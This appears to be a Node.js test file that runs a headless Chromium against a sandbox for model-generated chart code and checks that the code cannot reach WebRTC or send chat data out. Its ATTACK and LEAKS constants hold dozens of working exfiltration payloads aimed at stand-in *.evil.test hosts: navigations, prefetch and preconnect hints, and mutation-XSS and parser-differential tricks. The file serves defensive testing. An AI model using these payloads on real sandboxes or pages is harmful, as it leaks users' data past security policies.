/**
 * Run the host page in a real Chromium and attack it from model code.
 *
 * The test serves the host page on one port and a stand-in app page on
 * another, then drives a headless Chromium over the DevTools protocol. It
 * proves that model code cannot construct RTCPeerConnection, from its own
 * window or from any frame it can make, and that a blocked request reaches
 * the app as a violation. It also points model code at stand-in attacker
 * servers (*.evil.test, mapped to the loopback address) and counts what
 * reaches them: navigations with chat data, and resource hints.
 *
 * It runs only when CHROME_BIN names a Chromium binary, for example:
 * CHROME_BIN="/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" \
 *   node --test usercontent/webrtc.browser.test.mjs
 */

import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";

import { CONNECT, HELLO, INNER, scriptJson } from "./host.mjs";
import { responseHeaders } from "./serve.mjs";

const CHROME = process.env.CHROME_BIN;

// Each probe reports through the host page's own error channel, which is the
// only way out of the inner frame.
const ATTACK = `<script>
function report(r){parent.postMessage({type:${JSON.stringify(INNER)},kind:"error",message:"probe:"+JSON.stringify(r)},"*")}
function probe(label,get){try{var C=get().RTCPeerConnection;if(!C)return label+": none";new C();return label+": MADE"}catch(e){return label+": "+e.name}}
function frame(set){var f=document.createElement("iframe");set(f);document.body.appendChild(f);return f}
var R=[probe("self",function(){return window}),probe("parent",function(){return parent}),probe("top",function(){return top})];
var a=frame(function(){}),b=frame(function(f){f.src="about:blank"}),c=frame(function(f){f.srcdoc="<script>parent.x=RTCPeerConnection<\\/script>"});
R.push(probe("nosrc",function(){return a.contentWindow}),probe("aboutblank",function(){return b.contentWindow}));
var w=null;try{w=window.open("about:blank")}catch(e){}R.push("popup: "+(w?"OPEN":"none"));
fetch("https://blocked.example.com/x").catch(function(){});
setTimeout(function(){R.push(probe("srcdoc",function(){return c.contentWindow}),probe("aboutblank-late",function(){return b.contentWindow}),probe("frames0",function(){return frames[0]}),"x: "+(typeof window.x));report(R)},1500);
</script><p>chart</p>`;

// Each attack sends chat data to its own stand-in attacker host, in the
// host name as an attacker would.
const LEAKS = {
  navigate: (url) =>
    `<script>setTimeout(function(){location.href=${JSON.stringify(url + "nav?secret")}},300)</script><p>chart</p>`,
  anchor: (url) =>
    `<a id="l" href=${JSON.stringify(url + "click?secret")}>l</a><script>setTimeout(function(){document.getElementById("l").click()},300)</script>`,
  relProperty: (url) =>
    `<script>var l=document.createElement("link");l.rel="pre"+"connect";l.href=${JSON.stringify(url)};document.head.appendChild(l)</script>`,
  setAttribute: (url) =>
    `<script>var l=document.createElement("link");l.setAttribute("rel","dns-prefetch preconnect");l.setAttribute("href",${JSON.stringify(url)});document.body.append(l)</script>`,
  relList: (url) =>
    `<script>var l=document.createElement("link");l.href=${JSON.stringify(url)};document.head.appendChild(l);l.relList.add("pre"+"connect")</script>`,
  attrNode: (url) =>
    `<script>var l=document.createElement("link"),a=document.createAttribute("rel");a.value="pre"+"connect";l.href=${JSON.stringify(url)};l.setAttributeNode(a);document.head.appendChild(l)</script>`,
  prefetch: (url) =>
    `<script>var l=document.createElement("link");l.rel="pre"+"fetch";l.href=${JSON.stringify(url + "pf?secret")};document.head.appendChild(l)</script>`,
  insertHtml: (url) =>
    `<script>document.body.insertAdjacentHTML("beforeend","<link rel=pre"+"connect href=${url}>")</script>`,
  innerHtml: (url) =>
    `<script>var d=document.createElement("div");document.body.appendChild(d);d.innerHTML="<link rel=pre"+"connect href=${url}>"</script>`,
  relListSet: (url) =>
    `<script>var l=document.createElement("link");l.href=${JSON.stringify(url)};document.head.appendChild(l);l.relList="pre"+"connect"</script>`,
  setAttributeNS: (url) =>
    `<script>var l=document.createElement("link");l.href=${JSON.stringify(url)};document.head.appendChild(l);l.setAttributeNS(null,"rel","pre"+"connect")</script>`,
  attrNodeValue: (url) =>
    `<script>var l=document.createElement("link");l.href=${JSON.stringify(url)};l.setAttribute("rel","x");document.head.appendChild(l);l.getAttributeNode("rel").nodeValue="pre"+"connect"</script>`,
  namedItem: (url) =>
    `<script>var l=document.createElement("link"),a=document.createAttribute("rel");a.value="pre"+"connect";l.href=${JSON.stringify(url)};l.attributes.setNamedItem(a);document.head.appendChild(l)</script>`,
  movedAttr: (url) =>
    `<script>var x=document.createElement("a");x.relList.add("pre"+"connect");var a=x.getAttributeNode("rel");x.removeAttributeNode(a);var l=document.createElement("link");l.href=${JSON.stringify(url)};l.setAttributeNode(a);document.head.appendChild(l)</script>`,
  xmlEntity: (url) =>
    `<script>var d=new DOMParser().parseFromString('<!DOCTYPE x [<!ENTITY e "&#60;link xmlns=\\"http://www.w3.org/1999/xhtml\\" rel=\\"pre'+'connect\\" href=\\"${url}\\"/>">]><x>&e;</x>',"application/xml");document.head.appendChild(document.adoptNode(d.documentElement))</script>`,
  splitWrite: (url) =>
    `<script>document.write("<li");document.write("nk rel=pre"+"connect href=${url}>")</script>`,
  frameRealm: (url) =>
    `<script>var f=document.createElement("iframe");document.body.appendChild(f);var l=document.createElement("link");l.href=${JSON.stringify(url)};f.contentWindow.Element.prototype.setAttribute.call(l,"rel","pre"+"connect");document.head.appendChild(l)</script>`,
  prototypeSwap: (url) =>
    `<script>RegExp.prototype.exec=function(){return null};String.prototype.toLowerCase=function(){return "x"};var l=document.createElement("link");l.setAttribute("rel","pre"+"connect");l.href=${JSON.stringify(url)};document.head.appendChild(l)</script>`,
  templateParse: (url) =>
    `<script>var d=new DOMParser().parseFromString("<template><li"+"nk rel=pre"+"connect href=${url}></template>","text/html");var t=d.querySelector("template");document.head.appendChild(document.importNode(t.content,true))</script>`,
  templateParseHref: (url) =>
    `<script>var d=new DOMParser().parseFromString("<template><li"+"nk rel=pre"+"connect></template>","text/html");var c=document.importNode(d.querySelector("template").content,true);c.firstChild.href=${JSON.stringify(url)};document.head.appendChild(c)</script>`,
  nestedTemplate: (url) =>
    `<script>var d=new DOMParser().parseFromString("<template><div><template><li"+"nk rel=pre"+"connect href=${url}></template></div></template>","text/html");var c=document.importNode(d.querySelector("template").content,true);var t=c.querySelector("template");document.body.appendChild(c);document.head.append(t.content)</script>`,
  srcdocHint: (url) =>
    `<script>var f=document.createElement("iframe");f.srcdoc="<li"+"nk rel=pre"+"connect href=${url}>";document.body.appendChild(f)</script>`,
  srcdocAttr: (url) =>
    `<script>var f=document.createElement("iframe");f.setAttribute("srcdoc","<li"+"nk rel=pre"+"connect href=${url}>");document.body.appendChild(f)</script>`,
  nestedSrcdoc: (url) =>
    `<script>var f=document.createElement("iframe");f.srcdoc="<iframe srcdoc='&lt;li"+"nk rel=pre"+"connect href=${url}&gt;'></iframe>";document.body.appendChild(f)</script>`,
  parseSrcdoc: (url) =>
    `<script>var d=new DOMParser().parseFromString("<iframe srcdoc='&lt;li"+"nk rel=pre"+"connect href=${url}&gt;'></iframe>","text/html");document.body.appendChild(document.importNode(d.querySelector("iframe"),true))</script>`,
  // The document observer does not see into a shadow root.
  shadowInnerHtml: (url) =>
    `<div id=h></div><script>var s=document.getElementById("h").attachShadow({mode:"open"});s.innerHTML="<iframe srcdoc='&lt;li"+"nk rel=pre"+"connect href=${url}&gt;'></iframe>"</script>`,
  shadowSetHtml: (url) =>
    `<div id=h></div><script>document.getElementById("h").setHTMLUnsafe("<div><template shadowrootmode=open><iframe srcdoc='&lt;li"+"nk rel=pre"+"connect href=${url}&gt;'></iframe></template></div>")</script>`,
  // The frame's parser attaches a declarative shadow root before the
  // bootstrap runs.
  shadowStaticLink: (url) =>
    `<div><template shadowrootmode="open"><li` +
    `nk rel="pre` +
    `connect" href="${url}"></template></div><p>chart</p>`,
  shadowStaticSrcdoc: (url) =>
    `<div><template shadowrootmode="open"><iframe srcdoc='&lt;li` +
    `nk rel=pre` +
    `connect href=${url}&gt;'></iframe></template></div><p>chart</p>`,
  // Templates nested past the depth limit must not stop the observer.
  deepTemplateStatic: (url) =>
    `${"<template>".repeat(110)}${"</template>".repeat(110)}<iframe srcdoc='&lt;li` +
    `nk rel=pre` +
    `connect href=${url}&gt;'></iframe><p>chart</p>`,
  deepTemplateMarkup: (url) =>
    `<script>var h="";for(var i=0;i<110;i++)h+="<template>";document.body.insertAdjacentHTML("afterbegin",h);document.body.insertAdjacentHTML("beforeend","<iframe srcdoc='&lt;li"+"nk rel=pre"+"connect href=${url}&gt;'></iframe>")</script>`,
  // A custom element's attributeChangedCallback runs inside the cleaning,
  // when it removes a hint rel. Here it runs 99 templates deep, so a clean
  // that it starts must not count from that depth.
  reentryDepth: (url) =>
    `<script>customElements.define("x-o",class extends HTMLOptionElement{static get observedAttributes(){return["rel"]}attributeChangedCallback(n,o,v){if(v!==null)return;var p=new DOMParser().parseFromString("<li"+"nk rel=pre"+"connect href=${url}>","text/html");document.head.appendChild(p.querySelector("link"))}},{extends:"option"});var h="";for(var i=0;i<99;i++)h+="<template>";document.body.insertAdjacentHTML("beforeend",h);var c=document.body.lastElementChild.content;for(var i=1;i<99;i++)c=c.firstChild.content;c.appendChild(document.createElement("select"));var s=document.createElement("select");s.innerHTML="<option is=x-o rel=pre"+"connect>";customElements.upgrade(s);c.firstChild[0]=s.firstChild;document.body.appendChild(document.createElement("p"))</script>`,
  // A stack overflow inside a check must stop the change, not skip the check.
  stackAttr: (url) =>
    `<script>var l=document.createElement("link");l.href=${JSON.stringify(url)};l.setAttribute("rel","x");document.head.appendChild(l);var a=l.getAttributeNode("rel");function f(){try{f()}catch(e){try{a.value="pre"+"connect"}catch(e){}}}f()</script>`,
  stackAppend: (url) =>
    `<script>function f(){try{f()}catch(e){try{var p=new DOMParser().parseFromString("<li"+"nk rel=pre"+"connect href=${url}>","text/html");document.head.appendChild(p.querySelector("link"))}catch(e){}}}f()</script>`,
  // Markup that parses to a different tree the second time: the frame's
  // parse makes a declarative shadow root that the host's parse did not see.
  mutationShadow: (url) =>
    `<form><math><mtext></form><form><mglyph><style></math><div><template shadowrootmode="open"><iframe srcdoc="&lt;li&#110;k rel=&#112;reconnect href=${url}&gt;"></iframe></template></div><p>chart</p>`,
  mutationLink: (url) =>
    `<form><math><mtext></form><form><mglyph><style></math><li` +
    `nk rel="pre` +
    `connect" href="${url}"><p>chart</p>`,
  // A frame's src connects to its host before frame-src 'none' blocks it.
  iframeSrc: (url) =>
    `<iframe src=${JSON.stringify(url + "frame?secret")}></iframe><p>chart</p>`,
  iframeSrcScript: (url) =>
    `<script>var f=document.createElement("iframe");f.src=${JSON.stringify(url + "frame?secret")};document.body.appendChild(f)</script><p>chart</p>`,
  // The host parses the markup with scripting off, the frame with scripting
  // on. Only noscript parses differently; the other raw-text elements are
  // here to show that they do not.
  noscriptComment: (url) =>
    `<noscript><!--</noscript><li` +
    `nk rel="pre` +
    `connect" href="${url}">--></noscript><p>chart</p>`,
  noscriptAttribute: (url) =>
    `<noscript><p title="</noscript><li` +
    `nk rel=pre` +
    `connect href=${url}>"></p></noscript><p>chart</p>`,
  rawTextComment: (url) =>
    ["xmp", "noembed", "noframes", "iframe", "textarea", "title"]
      .map(
        (tag) =>
          `<${tag}><!--</${tag}><li` +
          `nk rel="pre` +
          `connect" href="${url}">--></${tag}>`,
      )
      .join("") + `<p>chart</p>`,
  plaintextComment: (url) =>
    `<p>chart</p><plaintext><!--</plaintext><li` +
    `nk rel="pre` +
    `connect" href="${url}">-->`,
};

function appPage(sandboxUrl, code) {
  const origin = new URL(sandboxUrl).origin;
  return `<!doctype html><body><script>
window.results=[];
var f=document.createElement("iframe");
f.setAttribute("sandbox","allow-scripts allow-same-origin");
f.setAttribute("referrerpolicy","no-referrer");
f.src=${JSON.stringify(sandboxUrl)};
addEventListener("message",function(e){
  if(e.source!==f.contentWindow||e.origin!==${JSON.stringify(origin)}||!e.data||e.data.type!==${JSON.stringify(HELLO)})return;
  var c=new MessageChannel();
  c.port1.onmessage=function(m){results.push(m.data)};
  f.contentWindow.postMessage({type:${JSON.stringify(CONNECT)}},${JSON.stringify(origin)},[c.port2]);
  c.port1.postMessage({type:"runUserCode",id:"r1",code:${scriptJson(code)},libraries:[],style:"",csp:{}});
});
document.body.appendChild(f);
</script></body>`;
}

/**
 * Serve the host page like serve.mjs, over plain http.
 *
 * The test has no TLS, so every `https:` source in the page's policy (header
 * and meta tag) becomes `http:`. An http attacker URL here then stands for an
 * https one in production.
 */
function serveHost() {
  const read = (name) =>
    readFileSync(new URL(`./${name}`, import.meta.url), "utf8");
  const headers = responseHeaders(
    JSON.parse(read("headers.json")),
    "development",
  );
  headers["Content-Security-Policy"] = headers[
    "Content-Security-Policy"
  ].replace(/\bhttps:/g, "http:");
  return createServer((request, response) => {
    const path = new URL(request.url, "http://x").pathname;
    const [file, type] =
      path === "/host.mjs"
        ? ["host.mjs", "text/javascript"]
        : ["index.html", "text/html"];
    response.writeHead(200, { ...headers, "Content-Type": type });
    response.end(read(file).replace(/\bhttps:/g, "http:"));
  }).listen(0);
}

async function listen(server) {
  await new Promise((resolve) => server.once("listening", resolve));
  return server.address().port;
}

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

/**
 * Start the host page, the app page and a headless Chromium.
 *
 * Returns:
 *   `{open, close}`: open(code, done) loads the app with that chart code and
 *   polls its results until done(results) or about 10 seconds pass.
 */
async function session() {
  const host = serveHost();
  const hostPort = await listen(host);
  const codes = new Map();
  const app = createServer((request, response) => {
    const key = new URL(request.url, "http://x").searchParams.get("run");
    response.writeHead(200, { "Content-Type": "text/html" });
    response.end(
      appPage(`http://abc123.localhost:${hostPort}/`, codes.get(key) ?? ""),
    );
  }).listen(0, "127.0.0.1");
  const appPort = await listen(app);
  const profile = mkdtempSync(join(tmpdir(), "usercontent-"));
  const debugPort = 9400 + Math.floor(Math.random() * 400);
  const chrome = spawn(
    CHROME,
    [
      "--headless=new",
      `--remote-debugging-port=${debugPort}`,
      `--user-data-dir=${profile}`,
      "--no-first-run",
      "--host-resolver-rules=MAP *.evil.test 127.0.0.1",
      "about:blank",
    ],
    // Its own process group, so close() can stop the helper processes too.
    { stdio: "ignore", detached: true },
  );
  const close = async () => {
    // Helpers that outlive the browser still write to the profile, so the
    // whole group stops at once.
    if (chrome.exitCode === null && chrome.signalCode === null) {
      const exited = new Promise((resolve) => chrome.once("exit", resolve));
      process.kill(-chrome.pid, "SIGKILL");
      await exited;
    }
    host.close();
    app.close();
    rmSync(profile, { recursive: true, force: true, maxRetries: 5 });
  };
  try {
    let targets;
    for (let i = 0; i < 50 && !targets; i++) {
      try {
        targets = await (
          await fetch(`http://127.0.0.1:${debugPort}/json`)
        ).json();
      } catch {
        await sleep(200);
      }
    }
    const socket = new WebSocket(
      targets.find((t) => t.type === "page").webSocketDebuggerUrl,
    );
    await new Promise((resolve) => socket.addEventListener("open", resolve));
    let next = 0;
    const pending = new Map();
    socket.addEventListener("message", (m) => {
      const d = JSON.parse(m.data);
      pending.get(d.id)?.(d);
    });
    const send = (method, params = {}) =>
      new Promise((resolve) => {
        const id = ++next;
        pending.set(id, resolve);
        socket.send(JSON.stringify({ id, method, params }));
      });
    const open = async (code, done) => {
      const key = String(codes.size);
      codes.set(key, code);
      await send("Page.navigate", {
        url: `http://127.0.0.1:${appPort}/?run=${key}`,
      });
      let results = [];
      for (let i = 0; i < 40 && !done(results); i++) {
        await sleep(250);
        const r = await send("Runtime.evaluate", {
          expression: "JSON.stringify(window.results||[])",
          returnByValue: true,
        });
        results = JSON.parse(r.result.result.value ?? "[]");
      }
      return results;
    };
    return {
      open,
      close: async () => {
        socket.close();
        await close();
      },
    };
  } catch (error) {
    await close();
    throw error;
  }
}

test(
  "model code cannot reach WebRTC or the network",
  { skip: !CHROME, timeout: 60_000 },
  async () => {
    const chrome = await session();
    try {
      const results = await chrome.open(ATTACK, (rs) =>
        rs.some((r) => r.message?.startsWith("probe:")),
      );
      const probe = results.find(
        (r) => r.type === "error" && r.message.startsWith("probe:"),
      );
      assert.ok(probe, `no probe report: ${JSON.stringify(results)}`);
      const lines = JSON.parse(probe.message.slice("probe:".length));
      console.log(
        lines.join("\n"),
        JSON.stringify(results.filter((r) => r !== probe)),
      );
      assert.ok(lines.length >= 10, lines.join("\n"));
      for (const line of lines)
        assert.doesNotMatch(line, /MADE|OPEN|x: function/, lines.join("\n"));
      assert.ok(
        results.some((r) => r.type === "ready"),
        JSON.stringify(results),
      );
      assert.ok(
        results.some(
          (r) =>
            r.type === "violation" &&
            r.origin === "https://blocked.example.com",
        ),
        JSON.stringify(results),
      );
    } finally {
      await chrome.close();
    }
  },
);

test(
  "model code cannot send chat data out by navigation or resource hints",
  { skip: !CHROME, timeout: 120_000 },
  async () => {
    const chrome = await session();
    const report = {};
    try {
      for (const [name, attack] of Object.entries(LEAKS)) {
        const requests = [];
        let connections = 0;
        const evil = createServer((request, response) => {
          requests.push(request.url);
          response.writeHead(200, { "Content-Type": "text/html" });
          response.end("x");
        }).listen(0, "127.0.0.1");
        evil.on("connection", () => connections++);
        const port = await listen(evil);
        const url = `http://secret-${name.toLowerCase()}.evil.test:${port}/`;
        const results = await chrome.open(attack(url), (rs) =>
          rs.some((r) => r.type === "ready"),
        );
        await sleep(1500);
        evil.close();
        report[name] = {
          requests,
          connections,
          errors: results
            .filter((r) => r.type === "error")
            .map((r) => r.message),
        };
      }
    } finally {
      await chrome.close();
    }
    console.log(JSON.stringify(report));
    for (const [name, { requests, connections }] of Object.entries(report)) {
      assert.deepEqual(requests, [], `${name}: ${JSON.stringify(report)}`);
      // A blocked navigation, or a frame src that the code sets, still
      // resolves the host name and opens a connection before the policy
      // check, so only requests count for it.
      if (!["navigate", "anchor", "iframeSrcScript"].includes(name))
        assert.equal(connections, 0, `${name}: ${JSON.stringify(report)}`);
    }
  },
);

// Each case returns a value to compare, or throws.
const LEGIT = `<script>var r={};function t(n,f){try{r[n]=f()}catch(e){r[n]="THROW "+e.message}}
t("srcdoc",function(){var f=document.createElement("iframe");f.srcdoc="<p>chart</p>";document.body.appendChild(f);return f.getAttribute("srcdoc")});
t("append",function(){var d=document.createElement("div");d.append("hello",document.createElement("b"));document.body.appendChild(d);return d.childNodes.length});
t("selectAdd",function(){var s=document.createElement("select");s.add(new Option("a","a"));s.options.add(new Option("b","b"));document.body.appendChild(s);return s.options.length});
t("svg",function(){var d=document.createElement("div");d.innerHTML="<svg><g><rect/></g></svg>";var s=document.createElementNS("http://www.w3.org/2000/svg","svg");s.appendChild(document.createElementNS("http://www.w3.org/2000/svg","rect"));d.appendChild(s);document.body.appendChild(d);return d.querySelectorAll("rect").length});
t("shadow",function(){var h=document.body.appendChild(document.createElement("div")),s=h.attachShadow({mode:"open"});s.innerHTML="<b>x</b>";return s.innerHTML});
t("deepTemplate",function(){var h="";for(var i=0;i<110;i++)h+="<template>";document.body.insertAdjacentHTML("beforeend",h);document.body.appendChild(document.createElement("p"));return "ok"});
setTimeout(function(){parent.postMessage({type:${JSON.stringify(INNER)},kind:"error",message:"probe:"+JSON.stringify(r)},"*")},300)</script>`;

test(
  "ordinary chart content still works",
  { skip: !CHROME, timeout: 60_000 },
  async () => {
    const chrome = await session();
    try {
      const results = await chrome.open(LEGIT, (rs) =>
        rs.some((r) => r.message?.startsWith("probe:")),
      );
      const probe = results.find(
        (r) => r.type === "error" && r.message.startsWith("probe:"),
      );
      assert.ok(probe, `no probe report: ${JSON.stringify(results)}`);
      assert.deepEqual(JSON.parse(probe.message.slice("probe:".length)), {
        srcdoc: "<p>chart</p>",
        append: 2,
        selectAdd: 2,
        svg: 2,
        shadow: "<b>x</b>",
        deepTemplate: "ok",
      });
    } finally {
      await chrome.close();
    }
  },
);
